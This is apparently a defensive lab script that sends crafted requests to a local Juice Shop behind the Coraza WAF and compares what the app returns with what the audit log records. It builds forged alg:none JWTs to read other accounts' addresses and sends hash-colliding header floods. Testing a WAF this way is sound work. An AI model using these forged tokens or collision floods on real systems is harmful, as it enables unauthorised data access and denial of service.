"""헤더를 바꿔 보내, 앱이 주소를 준 요청이 Coraza 감사 로그에 어떻게 남는지 본다. 실행 방법은 README.md에 있다."""

import base64
import json
import socket
import subprocess
import sys
import time
from pathlib import Path

PORT = 18092
HOST = "juice-shop.lab"  # 숫자 IP Host는 CRS 920350에 걸리므로 이름을 쓴다.


def token(user: int) -> str:
    """서명 없는 토큰. 이 앱이 받아 주는 취약점(Unsigned JWT)이 있어 서명 키 없이 시험할 수 있다."""
    parts = ('{"typ":"JWT","alg":"none"}', json.dumps({"data": {"id": user}}))
    return "Bearer " + ".".join(base64.urlsafe_b64encode(p.encode()).decode().rstrip("=") for p in parts) + "."


def same_hash(count: int) -> list[tuple[str, str]]:
    """ar과 c0는 Jackson의 이름 해시가 같다. 이어 붙인 이름도 모두 같다."""
    return [(format(i, "09b").replace("0", "ar").replace("1", "c0"), "1") for i in range(count)]


REQUESTS: list[tuple[str, list[tuple[str, str]]]] = [
    ("plain", [("Authorization", token(1))]),
    ("no-such-account", [("Authorization", token(999999))]),
    ("refused", [("Authorization", "Bearer a.b.c")]),
    ("expect", [("Authorization", token(1)), ("Expect", "100-continue")]),
    ("two-tokens", [("Authorization", token(1)), ("Authorization", token(2))]),
    ("same-hash-300", [("Authorization", token(1)), *same_hash(300)]),
    ("same-hash-400", [("Authorization", token(1)), *same_hash(400)]),
]


def send(name: str, headers: list[tuple[str, str]]) -> tuple[list[int], list[int]]:
    """받은 상태 줄의 코드를 차례로(100 뒤에 200이 오면 둘 다), 그리고 받은 주소의 주인."""
    lines = ["GET /api/Addresss HTTP/1.1", f"Host: {HOST}", "User-Agent: probe", "Accept: */*"]
    lines += [f"X-DefenseLoop-Test-Id: account-{name}", "Connection: close"]
    lines += [f"{key}: {value}" for key, value in headers]
    with socket.create_connection(("127.0.0.1", PORT), timeout=20) as conn:
        conn.sendall(("\r\n".join(lines) + "\r\n\r\n").encode())
        body = b""
        while chunk := conn.recv(65536):
            body += chunk
    text = body.decode("utf-8", "replace")
    statuses = [int(part.split(" ", 2)[1]) for part in text.split("\r\n") if part.startswith("HTTP/1.1 ")]
    content = text.rsplit("\r\n\r\n", 1)[1]
    addresses = json.loads(content)["data"] if statuses[-1] == 200 else []
    return statuses, sorted({address["UserId"] for address in addresses})


def main() -> None:
    container, out = sys.argv[1], Path(sys.argv[2])
    received = {f"account-{name}": send(name, headers) for name, headers in REQUESTS}
    time.sleep(2)
    log = subprocess.run(
        ["docker", "logs", container], check=True, capture_output=True, encoding="utf-8", errors="replace"
    )
    lines = {}
    for line in (log.stdout + log.stderr).splitlines():
        if line.startswith("{") and '"transaction"' in line:
            headers = json.loads(line)["transaction"]["request"].get("headers") or {}
            lines[(headers.get("x-defenseloop-test-id") or [""])[0]] = line
    with out.open("w", encoding="utf-8", newline="\n") as file:
        for name, (statuses, owners) in received.items():
            row = {"name": name, "received": statuses, "owners": owners, "log": lines.get(name)}
            file.write(json.dumps(row) + "\n")
            transaction = json.loads(lines[name])["transaction"] if name in lines else {}
            print(
                name,
                "받은 코드",
                statuses,
                "주소의 주인",
                owners,
                "기록된 코드",
                transaction.get("response", {}).get("status"),
            )


main()
